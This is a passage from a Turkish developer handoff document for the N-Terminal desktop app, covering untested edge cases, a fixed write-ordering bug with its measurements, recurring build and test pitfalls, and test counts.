  bakıyor: aradaki eşleşmede görüntüleyici "satır gösterilen kısmın dışında"
  diyor; o satıra gitmenin yolu yok.
- **Sözdizimi renklendirmesinin açık uçları** (§1.29):
  - Büyük dosyayı OKURKEN her belirteç paketi tablonun değişen dilimlerini
    yeniden çiziyor. Geliştirme yapısında 7.940 satırlık CSS'te 170-200 ms'lik
    2-3 ek uzun görev (renksiz açılış zaten 2 × 300 ms); 3.000 satırda bir ek
    ~100 ms. Üretim yapısında ölçülmedi (React'ın geliştirme kipi öğe başına
    ek iş yapıyor, profilde ~290 ms).
  - Markdown'daki kod blokları gömülü dili ancak o dil iş parçacığında daha
    önce yüklendiyse boyuyor (gömülü diller tembel, ayrıca yüklenmiyor).
  - macOS'ta (WKWebView) denenmedi. JS motoru `v` bayrağı yoksa ES2018'e
    düşüyor (`target: "auto"`), modül iş parçacığı Safari 15+ istiyor.

### 2.9 Windows'ta dışarıdan dosya bırakmak — DENENMEDİ

**Şüphe.** Gezgin'den N-Terminal penceresine bir dosya bırakılınca WebView2
dosyayı açıp arayüzün yerine koyabilir; arayüz uygulama yeniden başlayana dek
gider. Sebep: `dragDropEnabled: false` iken Tauri yakalayıcı takmıyor ve wry
`SetAllowExternalDrop(false)`ı YALNIZCA yakalayıcı varken çağırıyor
(`wry/src/webview2/mod.rs`), yani dışarıdan bırakmayı WebView2 kendisi
işliyor. Sayfada dosya bırakmayı karşılayan bir işleyici, Rust'ta da gezinmeyi
sınırlayan bir şey (`on_navigation`) yok.

**macOS'ta ölçüldü (8 Ekim): sorun yok.** Ekran dışı WKWebView'de sayfa
`dragover`da `Files` türünü görüyor ama WebKit bırakmayı reddediyor (işlem 0)
ve sayfa yerinde kalıyor.

**Denemesi:** Windows'ta bir dosyayı (.txt, .png) Gezgin'den pencerenin
herhangi bir yerine bırak; arayüz dosyayla değişirse doğrulanmış olur.

**Düzeltme önerisi:** sayfa genelinde, YALNIZCA dosya sürüklemelerinde
(`dataTransfer.types` içinde `Files`) `dragover`da `preventDefault()` +
`dropEffect = "none"`, `drop`ta `preventDefault()`. İç sürüklemeler (sekme,
grup, favori) `Files` taşımadığı için etkilenmez; düzeltmeden sonra onları ve
mac'teki davranışı yeniden dene.

### 2.10 Sessions bölümünün açık uçları

Bkz. §1.40.

- **Kayıt biçimleri belgelenmiş bir arayüz değil.** Araç güncellenince okuyucu
  sessizce boş dönebilir; `agents.rs`te her okuyucunun başında dayandığı alanlar
  yazıyor.
- **opencode, Copilot CLI, Cursor ve aider yok.** Biçimleri doğrulanmadı; tahmine
  dayanan bir okuyucu yanlış oturumu sürdürürdü. Yeni araç: `lib/agents.ts`e bir
  satır, `agents.rs`e okuyucusu.
- **`.zshrc`de taşınmış kayıt klasörü** (`CODEX_HOME` gibi) Dock'tan açılan
  uygulamaya ulaşmıyor.
- **Windows'ta takma adla açılan Qwen tanınmıyor.** npm paketindeki betiğinin adı
  `cli-entry.js`; macOS'ta `qwen` bağlantısı üzerinden açıldığı için sorun yok.
  Gemini'nin betiği `gemini.js`, tanınıyor.
- **Güncellemeden sonra geri açma** (§1.11) gerçek Claude ve gerçek kurucuyla
  denenmedi.
- **Aynı klasörde iki Codex, Gemini ya da Qwen sekmesi** varken araç içinde `/new`
  yazılırsa yeni kaydın hangi sekmede olduğu bilinemiyor; sekme eskisini gösteriyor.

### 2.11 MCP'nin açık uçları

Bkz. §1.41.

- **bash ve zsh geçmişi token'ı saklıyor.** N-Terminal'in kendi kayıtları
  yıldızlıyor, kabuğun dosyasına karışmıyor. Çare token'ı yenilemek.
- **`run_command` tek satır.** Çok satırlı komut için kabukların yapıştırma kipi
  ayrı ayrı denenmeli.
- **`cmd` çıkış kodu vermiyor.** `@echo off` demeyen toplu iş dosyasında da komut kutusu
  ilk satırda geri geliyor, dosya sürerken (bkz. §1.41).
- **`wait_command` gerçek bir Claude Code ya da Codex sohbetinde denenmedi**, yalnızca
  aynı HTTP üzerinden.
- **macOS ve Linux'ta denenmedi.**

### 2.12 Portlar ve projelerin açık uçları

Bkz. §1.43.

- **Komutunu bildirmeyen kabukta** (fish, özel profil) yeniden başlat yok: komutun
  çalıştığı bilinmiyor. Durdurmak da Ctrl+C ile değil, portu açan süreci kapatarak.
  `cmd`de ikisi de çalışıyor (bkz. §1.41).
- **Hot Reload yalnızca .NET'te.** Desteklenmeyen bir değişiklikte `dotnet watch`
  sekmesinde yeniden başlatmayı soruyor; sayfa bu soruyu yanıtlamıyor.
- **Maven ve Gradle'da** yalnızca Spring Boot, Quarkus ve `application` eklentisi
  tanınıyor; Python'da adı `app` olan Flask ve FastAPI uygulaması. Bu araçlar geliştirme
  makinesinde kurulu değil: komutları ve çıktıları testte, gerçeğiyle denenmedi.
- **Rastgele port veren sunucu** adresini yazmıyorsa portu "Yardımcı portlar"da kalıyor.
- **Bir grupta en çok 12 proje**, üç düzey derinlik (`projects.rs`).
- **Uygulama yeniden açılınca** hiç gösterilmemiş sekmenin "Son çıktı"sı yok: kabuğu
  sekmeye ilk gidişte doğuyor.
- **Ağdan erişim** (§1.46): IIS Express tanınmıyor, portu sistemin görünüyor. Yalnızca IPv6
  olan ağda adres yok. `localhost`tan başka bir yerel adla (`app.localhost`) ya da portsuz
  (80 ve 443: `http://localhost/`) çağrılan API çevrilmiyor. Linux'ta Vite, köprünün
  tuttuğu portu dolu sayıp başka porta geçebilir. **Denenmedi:** başka bir cihaz, güvenlik
  duvarı engellerken izin akışı (denenen bilgisayarda şirket ilkesiyle kapalıydı), sanal kart
  varken adres seçimi, macOS ve Linux.

### 2.13 Birkaç milisaniye arayla giden yazmalar sıra değiştiriyordu — ÇÖZÜLDÜ

Art arda gönderilen yazmalar terminale yer değiştirmiş varabiliyordu. §1.44'ün ölçümünde
bulundu; iki iletişim yolunda da, 0.4.25 ve öncesinde de vardı. Elle yazmada (10-33 ms
arayla 480 yazma) görülmedi.

**Kök neden.** `invoke` çağrılarının birbirine göre sırası yok ve sıra iki yerde bozuluyor:

- **Rust'ta, çoğu.** `pty_write` `async`: her çağrı ayrı bir görev, yazma da ayrı bir iş
  parçacığında oturumun kilidini bekliyor. Önce gelen önce almayabiliyor.
- **Tarayıcının istek katmanında, azı** (400-1000 yazmada 0-6). Çağrı uygulamanın ana iş
  parçacığına zaten yer değiştirmiş varıyor, hep art arda gelen ilk birkaç istekte. Olası
  sebep 5 saniyede bir giden CORS ön isteği; kanıtlanmadı.

**Çözüm** ([`lib/writeQueue.ts`](src/lib/writeQueue.ts)). Bir sekmenin aynı anda en fazla
bir yazma çağrısı yolda. O dönene kadar gelenler bekliyor, hepsi bir sonraki çağrıda dizi
olarak gidiyor; Rust her birini ayrı yazıyor (`pty::write_each`). Sırada kimse yoksa yazma
çağrıldığı anda çıkıyor.

Kararlar:

- **Kuyruk arayüzde, Rust'ta değil.** Rust'taki bir kuyruk ancak varış sırasını koruyabilir,
  o da bozuk. Çağrıya numara verip Rust'ta dizmek, hiç gelmeyen numara için süre sınırı
  isterdi; tek bir kayıp numara sekmeyi yazılamaz yapardı.
- **Yazma başına bir çağrı değil.** Denendi: yavaş sayfada fare hareketi ve tekerlek
  birikiyor, ardından basılan tuş 0,3-1,1 saniyede varıyordu.
- **Tek metinde birleştirmek de değil.** Yazmanın sınırı programa anlam taşıyor: Esc ile `a`
  aynı yazmada `Alt+A`.
- **Esc'ten sonrası bir sonraki çağrıya kalıyor.** `x`, Esc, `a` aynı çağrıda ayrı ayrı
  yazılınca bile program 60 denemenin 55'inde `Alt+A` gördü; bu kuralla hiç.
- **Sekme kapanırken ve aynı kimlikle yeniden açılırken bekleyenler bırakılıyor**, çağıranları
  hata alıyor. Yeni oturum eskisinin yoldaki yazmasını beklemiyor.

**Aynı yolda ikinci hata, o da gitti.** Bekleyen her yazma Rust'ta bir iş parçacığı
tutuyordu ve tavan (tokio, 512) bütün sekmelere ortak: girdisini okumayan bir programa 600
yazma gidince ÖTEKİ sekmeye basılan tuşlar da gitmiyordu. Artık sekme başına en fazla bir
yazma bekliyor.

**Ölçüldü** (25 Aralık 2026, Windows 11; geliştirme derlemesi, arayüz gömülü, gerçek CSP;
gerçek pencerede, xterm'in girdisinden):

| | Önce | Sonra |
|---|---|---|
| Aynı anda 1000 numaralı yazma (5 tur), yer değiştiren | 30-58 | 0 |
| 4 ms arayla 300 (5 tur) | 3-6 | 0 |
| 1 ms ve 4 ms arayla 2000 | 99 ve 50 | 0 |
| Ok, Enter, Tab: aynı anda 1000 (3 tur), 4 ms arayla 300 (5 tur) | 180-922 ve 15-142 | 0 |
| Fare hareketi: 7 ms arayla 80 bildirim (5 tur) | 4-10 | 0 |
| Terminalin art arda 256 yanıtı (3 tur) | 10-20 | 0 |
| Otomatik yazma benzetimi: ad, Tab, parola, Enter (40 kez) | 30'u bozuk | 0 |
| Tarayıcının gerçek tuş olayı, beklemeden 400 harf (5 tur) | 5'i bozuk | 0 |
| Tuşun ekrana dönmesi, ortanca (100 ve 33 ms arayla) | 23,3 ve 28,2 ms | 24,1 ve 28,7 ms |
| Aynısı, arkadaki sekmede kesintisiz çıktı akarken | 17,2 ve 31,0 ms | 19,9 ve 28,9 ms |
| Fare hareketinin ardından basılan tuşun programa varması, ortanca | 9,6 ms | 11,2 ms |
| Aynısı, yavaş sayfada | 12,4 ms | 22,2 ms |
| 1 MB yapıştırma | 4,9-5,0 s | 4,6-4,7 s |
| Bir sekme tıkalıyken uygulamanın iş parçacığı | 540 | 35 |
| O sırada öteki sekmeye basılan 40 tuş | 8 sn'de hiçbiri | hepsi |

Tuş süreleri iki sürüm dönüşümlü, çıktı akarken olanı aynı anda ölçülerek. Makine o sırada
doluydu; boşken eski sürüm 17 ms. "Yavaş sayfa": arayüzün ana iş parçacığı altı kat
yavaşlatıldı, bildirimler 7 ms arayla. Oradaki fark sıranın bedeli: tuş, yoldaki çağrının
dönmesini bekliyor.

Ayrıca gerçek pencerede: tıkalı sekme arayüzden kapandı (10 ms), yazma sürerken kapatılan
sekmenin ardından yeni çağrı çıkmadı; ikisinde de geride süreç ya da iş parçacığı kalmadı.
Girdisini okumayan program uyanınca bekleyen 768 KB ile ardındaki 600 yazmayı eksiksiz ve
sırayla aldı. Yeniden başlatılan sekmeye yazılan 300 parça yeni kabuğa sırayla vardı. Komut
kutusu ve Ctrl+C çalışıyor. Testler: `writeQueue.test.ts`, `pty_tests.rs`.

**Sınırları.**

- Sıra `api.ptyWrite`ın sırası. Sayfadan doğrudan `invoke("pty_write")` çağıran bir ölçüm
  kuyruğu atlar ve hâlâ ters sıra görür; `data` artık metin değil, metin dizisi.
- `pty_write_bytes`in arayüzde çağıranı yok; eklenirse kuyruğa girmeli (test bakıyor).
- Yanıtı hiç dönmeyen bir yazma çağrısı, sekme kapatılana ya da yeniden başlatılana dek o
  sekmenin yazmasını durdurur. Bilinen tek yolu (yedek iletişim yolunda, JSON'da taşınamayan
  yarım emoji) kapalı: yarım emoji gönderilmeden atılıyor.
- Emoji iki ayrı yazma olarak gelirse kayboluyor. Öncesinde de öyleydi; yanındaki metin
  etkilenmiyor.
- Gerçek bir parola yöneticisi ve metin genişletici denenmedi. macOS, Linux ve sürüm
  derlemesinde ölçülmedi.

### 2.14 Claude bildiriminin açık uçları

Bkz. §1.45.

- **macOS'ta denenmedi**: izin sorusu, afiş ve tıklama.
- **Kurulu sürümde tıklama denenmedi** (bildirimin kendisi orada çıkıyor, kullanıcı
  gördü). Kısayolun kimliğiyle COM tıklaması ayrı bir betikle doğrulandı, N-Terminal'in
  sürüm derlemesiyle değil.
- **Uygulama kapalıyken** eski bildirime basmak onu açmıyor (`LocalServer32` yok).
- **Bir saniyeden kısa tur** iki okuma arasında kalabiliyor.
- **Kaldırınca** `AppUserModelId` altındaki üç değer kayıt defterinde kalıyor.
- **Ekranda bekleyen başka bir bildirim** (ör. Claude masaüstününki) varsa afiş onun
  kapanmasını bekliyor; Windows'un sırası.

### 2.15 İşlerin açık uçları

Bkz. §1.47.

- **Gerçek hesapla denenmedi** (kullanıcı atladı, 31 Aralık 2026). Orada bakılacaklar:
  Türkçe işte "bitti" ile "soru sordu" ayrımı (kararı Claude Code'un küçük bir isteği
  veriyor), arkadaki `auto` izin kipi (izin seçilmeyen iş onunla çalışıyor), gerçek sınır
  iletisi, uzun sohbet sürdürülürken çıkabilen "Resume this conversation?" penceresi.
- **macOS ve Linux'ta denenmedi.** macOS'ta PATH oturum kabuğundan okunuyor (`login_path`).
- **Kendi worktree'sindeki session'a iş verilemiyor.** İş bitince worktree silinmesin diye
  session listede kalıyor, sonraki iş de orada kendi izniyle çalışamazdı.
- **Sekmeden İşler'e dönüş düğmesi yok.** Çizimde vardı, `TerminalArea.tsx`i değiştirmek
  gerekiyor.
- **Arkada kalan komut.** Claude bir testi arkada başlatıp bitirirse iş kapanınca test de
  kapanıyor, sonuçta söylenmiyor.
- **Sonraki sürümler.** Denetim komutu (kalırsa çıktısını Claude'a geri vermek), değişen
  dosyalar, işi böldürme, MCP'den iş önerme; ardından ayrı worktree'lerde paralel iş ve
  Codex. İzni sayfadan yanıtlamak mümkün (`PermissionRequest` kancası) ama "N-Terminal izin
  vermez" kuralını değiştirir, kullanıcıya sorulmalı.

### 2.16 Sıkı'nın açık uçları

Bkz. §1.48.

- **macOS'ta denenmedi.** Yalnız başlık çubuğu (pencere düğmeleri solda) başsız tarayıcıda
  ölçüldü; dar pencerede sürüm ve uygulama adı Windows'takinden erken gizleniyor.
- **Gerçek Claude ile denenmedi.** "Çalışıyor" ve "Sizi bekliyor" işaretleri sahte veriyle.
- **README görselleri.** `ayarlar.png` dört kartla yeniden çizildi; öteki beşi hâlâ 0.4.4
  arayüzünden.
- **Çizimden ayrılan yerler.** Dosya türü ve git durumu bugünkü simgelerle; çok geniş
  ekranda session listesine klasör sütunu gelmiyor; Ayarlar'daki aramada sonucun bugünkü
  değeri yazmıyor; Portlar'ın "Son çıktı" kutusu uzun satırı yana kaydırıyor.
- **Varsayılan yapmak** ya da eski tasarımları kaldırmak kullanıcının kararı.

---

## 3. Tekrar ısıracak tuzaklar

Bunlar bir kez bedeli ödenmiş ve tekrar karşılaşılması çok muhtemel şeyler.

**Sıcak değiştirme (HMR) depoyu boş bir örnekle kurabiliyor.** Bir modülün
dışa aktarımları değiştiğinde Vite tam yeniden yükleme yapıyor; zustand deposu
yeni ve BOŞ bir örnekle kuruluyor, `bootstrap()` ise koşmamış oluyor. Görülen
belirtiler: bütün rozetler `?` (profiller boş), terminal ekranı boşalıyor,
`workspace.json` boşalıyor. Gerçek bir hata sanıp kovalamadan önce **temiz
yeniden başlat**. Rust ya da `TerminalSession` değiştiyse zaten yeniden
başlatmak şart: canlı oturumlar eski sınıfla kalıyor.

**Çalışan geliştirme uygulamasında Rust tarafı eski kalabilir.** Arayüz Vite ile
canlı yenileniyor; Rust ise yalnızca uygulama YENİDEN başlatılınca yeni ikiliye
geçiyor. Belirti: yeni bir komut çağrılınca `Command git_stash_push not found`
(Tauri'nin "kayıtlı değil" iletisi) — oysa komut kaynakta kayıtlı, testler yeşil ve
düğme ekranda. Gerçekten yaşandı: kullanıcı Stash'e bastı, açık uygulama saatler
önce derlenmiş bir ikiliyle çalışıyordu. Kod hatası sanmadan önce üç şeye bak:
`ps -o lstart= -p <pid>` (sürecin başlangıcı), `stat target/debug/nterminal`
(derleme zamanı) ve `strings target/debug/nterminal | grep <komut>` (komut ikilide
var mı). Çözüm uygulamayı kapatıp `npm start`. Uygulamayı BAŞKA bir süreç ya da
oturum başlattıysa öldürme: içinde kullanıcının sekmeleri ve kabukları var.
`cargo test` de `target/debug/nterminal`i yeniden üretiyor (`tests/` dizini
olduğu için ikili de derleniyor); çalışan sürece dokunmuyor ama bir sonraki
başlatma yeni ikiliyi alıyor. Tersi de ısırıyor: `cargo test --lib <süzgeç>`
ikiliyi ÜRETMİYOR. Rust'ı değiştirip yalnızca `--lib` koşan biri elle denemede
eski ikiliyi çalıştırır (§2.6'da oldu: diskte düzeltmenin önceki hâli
kalmıştı); elle denemeden önce `cargo build`.

Yeniden başlatırken ikinci tuzak: `npm start` `Port 5273 is already in use` ile
düşebiliyor (`vite.config.ts` `strictPort: true`, `tauri.conf.json` `devUrl`
sabit). Portu çoğu zaman başka bir oturumun eskiden başlattığı Vite tutuyor ve o
oturumun uygulaması da ona bağlı. Öldürmeden önce sahibine bak
(`lsof -nP -iTCP:5273 -sTCP:LISTEN`, sonra `ps -o ppid=` zinciri ve
`CLAUDE_CODE_SESSION_NAME`); kullanıcıya söyle. Uygulamanın eski kalmasının
sebebi de çoğunlukla buydu: ikili `tauri dev` olmadan doğrudan çalıştırılmış,
yani Rust'ı izleyip yeniden başlatan izleyici yoktu.

Tersi: `tauri dev` çalışırken `src-tauri` altındaki HER dosya değişikliği
(`*_tests.rs` ve düzenleyicinin `*.tmp.<pid>` geçici dosyaları dâhil) "File …
changed. Rebuilding application…" ile uygulamayı yeniden derleyip yeniden
başlatıyor; kullanıcı o sırada çalışıyorsa penceresi yenilenir, süren komutlar
ölür (çalışma alanı geri yüklenir). Rust dosyasına dokunmadan önce
`ps -ax | grep "tauri dev"` ile bak, dokunacaksan değişiklikleri tek seferde yap
ve söyle. `cargo test` yalnızca `target/`a yazdığı için izleyiciyi tetiklemiyor.

**Araç zinciri kaçış dizilerini yiyor.** Kabuk heredoc'u ya da Python
üzerinden dosyaya `\n`, `\r\n`, `\ ` yazarken tek/çift ters bölü kolayca
kayıyor. Bu oturumda üç kez oldu: bir test dosyası ayrıştırılamaz hâle geldi,
bir PowerShell betiği bozuldu, iki kaynak dosyaya **NUL baytı** girdi (git
dosyayı ikili saydı ve sözlük testinin kaynak taraması sessizce bozuldu).
Kaçış içeren içerikte `Edit` aracını kullan; yazdıktan sonra
`python -c "print(open(p,'rb').read().count(b'\x00'))"` ile kontrol et.
Sonraki oturumda aynı tuzak dört kez daha ısırdı: tırnaklı heredoc (`<<'PY'`)
bile `\\x03` yazımını ham **ETX baytına** çevirdi ve yoruma denetim karakteri
girdi; Python `write_text` iki dosyayı **CRLF**'ye döndürdü (`.gitattributes`
LF diyor). Kaçış gerekiyorsa `chr(92) + "x03"` gibi kur; yazdıktan sonra
`git ls-files --eol` ve `[x for x in b if x < 32 and x not in (9, 10)]` ile
bak.

**Fast Refresh ref'leri koruyor, depoyu değil.** `useStore.ts` düzenlenince
depo sıfırdan kuruluyor ama bileşen ref'leri yaşamaya devam ediyor. "Bir kez
koştum" diyen bir ref, yeni depo için hiç koşmamış bir işi koşmuş sayar —
açılış böyle takıldı (§1.12). Tek seferlik işler için koruma ref değil,
deponun kendi durumu olmalı.

**Uzak masaüstü önde değilse tuş gönderilemez, ekran alınamaz.** RDP penceresi
küçültülmüş ya da arkadaysa `GetForegroundWindow` sıfır dönüyor, `SendKeys`
"Erişim engellendi" veriyor, `CopyFromScreen` kilit ekranını ya da bayat kareyi
yakalıyor; `LogonUI`ye bakmak da yanıltıyor (başka bir oturumun kilidi olabilir,
`SessionId` karşılaştır). Doğrulamayı buna bağlama: WebView2'yi
`WEBVIEW2_ADDITIONAL_BROWSER_ARGUMENTS=--remote-debugging-port=9222` ile aç ve
Chrome DevTools Protocol'den sür — `Input.insertText`, `Input.dispatchKeyEvent`,
`Page.captureScreenshot` ön plan istemiyor. Sürücü:
`.claude/skills/calistir/cdp.mjs`. Geliştirme derlemesinde gerçek Ctrl+Shift+C
WebView2'nin DevTools kısayolu; sayfaya hiç ulaşmıyor, CDP'den gönderilen
ulaşıyor.

**`Platform` gibi ortam değişkenleri kabuklara sızıyor.** Uygulama kendi
sürecinin ortamını açtığı her kabuğa veriyor. Geliştirme kipinde bu ortam
`vcvars64`ten geliyor. Bir kabuk aracının beklenmedik davranışı varsa önce
`Get-ChildItem env:` ile NTerminal içindeki ortamı normal terminaldekiyle
karşılaştır.

**Kabuk profilindeki genel değişkenler pakete sızıyor.** `~/.zshrc`deki
`export APPLE_SIGNING_IDENTITY="CopyBoard Dev"` başka bir proje içindi ama Tauri
onu her `tauri build`de okuyor ve `bundle.macOS.signingIdentity`nin önüne
koyuyor: NTerminal paketleri CopyBoard'un sertifikasıyla imzalanıyordu, kurulum
öncesi DMG'ye bakan `codesign -dvv` gösterince fark edildi. Claude oturumlarının
Bash aracında değişken YOKTU; yani aynı komut aracın içinden imzasız,
kullanıcının terminalinden CopyBoard imzalı paket üretiyordu. `npm run bundle`
artık değişkeni devralmıyor (`scripts/run.mjs` → `macSigningEnv`); `npx tauri
build`ı doğrudan koşan hâlâ devralır.

**Platform yapılandırması dizileri birleştirmiyor.** `tauri.macos.conf.json`
temel dosyanın üstüne JSON Merge Patch (RFC 7396) ile biniyor: nesneler alan
alan birleşiyor ama `app.windows` gibi DİZİLER olduğu gibi değişiyor. Mac
dosyası pencereyi yalnızca kendi üç farkıyla yazdığı için 30 Ağustos'tan beri
mac'te `dragDropEnabled: false`, başlık, boyut, asgari boyut ve koyu açılış
yoktu. Belirti "gruplar mac'te sürüklenmiyor" oldu: açık kalan yakalayıcı
yüzünden wry sürüklemeyi WKWebView'e hiç iletmiyor; sürükleme başlıyor ama
sayfaya `dragover`/`drop` gelmiyor (sekme ve favori sürüklemesi de aynı yoldan).
Platform dosyası pencerenin TAMAMINI yazmalı; temel pencerede bir değer
değişince mac dosyası da değişmeli — `tauriConfig.test.ts` ikisini bağlıyor.
Çalışan uygulamada denetim: pencerenin başlığı (Pencere menüsü, AX) "Tauri
App" ise pencere tanımı uygulanmıyor demektir.

**Sürüklerken düzen değişmemeli.** WebKit (macOS) sürüklemeyi başlatmadan önce
sürüklenen öğenin hâlâ fare basılan noktada olduğuna bakıyor; `dragstart`ta
eklenen bir öğe onu kaydırırsa sürüklemeyi sessizce iptal ediyor
(`dragstart`ın hemen ardından `dragend`). Başlasa bile kayan satırlar yüzünden
tutulup yerinde bırakılan öğe başka yere düşüyor — ikisi de ölçüldü: kenar
çubuğu her grubun sonuna bir bırakma alanı ekliyordu. Artık sürükleme hiç öğe
eklemiyor, listenin sonu "Sekme ekle" satırı; `dnd.test.tsx` öğe sayısını
bağlıyor. Sürüklenene yalnızca yerleşimi değiştirmeyen stil (opaklık) ver.

**Terminale yazılan metin yeniden ölçülendirmeye uyum sağlamaz.** Ortalanmış
ya da tam genişlikte bir şey çizilecekse tampona yazmak yerine DOM katmanında
çizilmeli (`TerminalBlocks` bunu yapıyor).

**Elle tutulan listeler.** Yeni bir ayar satırı `data-setting` taşımalı ve
`settingsIndex.ts` içine yazılmalı; yeni bir metin iki dilde tanımlanmalı ve
kullanılmalı. Üçünün de testi var ve düşen test "bir liste güncellenmedi"
demek, "kod bozuk" değil.

**Kuyruğa giden çağrıyı eşzamanlı `expect` göremez.** Git yazma işlemleri
`gitWrite` kuyruğunda mikro-görev olarak `api`ye gidiyor. "Şu çağrılmadı" diyen
bir test `fireEvent`ten hemen sonra `expect` yaparsa çağrıdan ÖNCE çalışır ve
koruma kalksa bile geçer; `await act(async () => {})` ile bekle. Aynı sebeple
"ikinci tetikleme yok sayılıyor" testi ilk işlem SÜRERKEN saymamalı: koruma
kalkınca da ikinci işlem kuyrukta bekler ve sayı 1 görünür. İlkini bitirip
kuyruğun boşalmasını bekle, SONRA say. İkisi de mutasyonla (koruma kaynakta
bozulup testin düştüğünü görerek) yakalandı; test yazarken bu denetimi yap.

**Modül düzeyindeki kuyruk testler arasında sızıyor.** `gitWrite` kuyruğu
`useStore.ts` modülünün değişkeni; bir testin çözülmemiş bıraktığı söz sonraki
her testin yazma işlemini sonsuza dek bekletiyor ve hata kırılan testte değil
ilgisiz bir testte görünüyor. `gitCommit.test.tsx` bekleyen sözleri `afterEach`te
çözüyor; elle çözülen yeni bir söz kuruyorsan aynı yardımcıyı (`bekleyen`)
kullan.

**xterm'in kendi yumuşak kaydırması dolu tamponda akan çıktıyla bozuluyor.**
`smoothScrollDuration` açıkken kaydırma tamponu sınırdaysa gelen her satır
süren animasyonu iptal ediyor (`Viewport._sync`): tekerleğin yarısından fazlası
kayboluyor, `scrollToBottom()` yarıda kalıyor. Akıcılık `lib/wheelScroll.ts`te;
seçenek 0'da kalmalı (§1.32).

**Claude masaüstü uygulamasından başlatılan program HKCU'ya kendi kopyasını yazıyor.**
Uygulama paketli; ondan doğan süreçlerin `HKCU\Software` yazmaları yalnızca pakette
görünüyor, geri okuyunca da orada duruyor. Windows kabuğu görmediği için bildirim
tıklaması hiç gelmedi ve hata kodda sanıldı (§1.45). Kabuğun okuduğu bir kaydı denerken
örneği Terminal panelinden başlat.

---

## 4. Doğrulama

```bash
npm test
```

TypeScript tip denetimi + vitest + cargo. Rust testleri doğrudan `cargo test`
ile koşulamıyor (bkz. `scripts/win-env.ps1`). Ayrıntı ve sık düşen testlerin
anlamı için `.claude/skills/testler/SKILL.md`.

Son ölçüm (4 Ekim, fark penceresinde ve görüntüleyicide düzenleme, macOS,
`--dir src`): **1833 arayüz testi** (111 dosya; 1832 geçti, 1 atlandı),
**270 Rust birim + 13 entegrasyon testi**, tip denetimi temiz. Atlanan
`tauriConfig.test.ts` › "şablon kurulu Tauri CLI'nin şablonundan kaymamış": WiX
şablonu yalnızca CLI'nin Windows derlemesinde var, mac'te ve CI'ın ubuntu işinde
"uygulanamaz"; denetim CI'da Windows paket işinin ayrı adımı. (30 Eylül,
Windows: 1710 / 104 dosya, 268 + 13.)

Sayıyı depo DIŞINDAKİ testler şişirebiliyor: `npx vitest run` ana checkout'ta
`.claude/worktrees/` altındaki iç içe worktree'lerin test dosyalarını da topluyor
(git onları yok sayıyor ama vitest saymıyor). Bu ölçümde 91 dosya daha geliyordu ve
bir oturum bir süre 2889 test bildirdi. Gerçek sayı için yalnızca izlenen dosyaları
içeren bir kopyada ya da `--exclude '.claude/**'` ile koştur; worktree'lerden biri
yarım işteyse ana paket de onun yüzünden düşebilir.
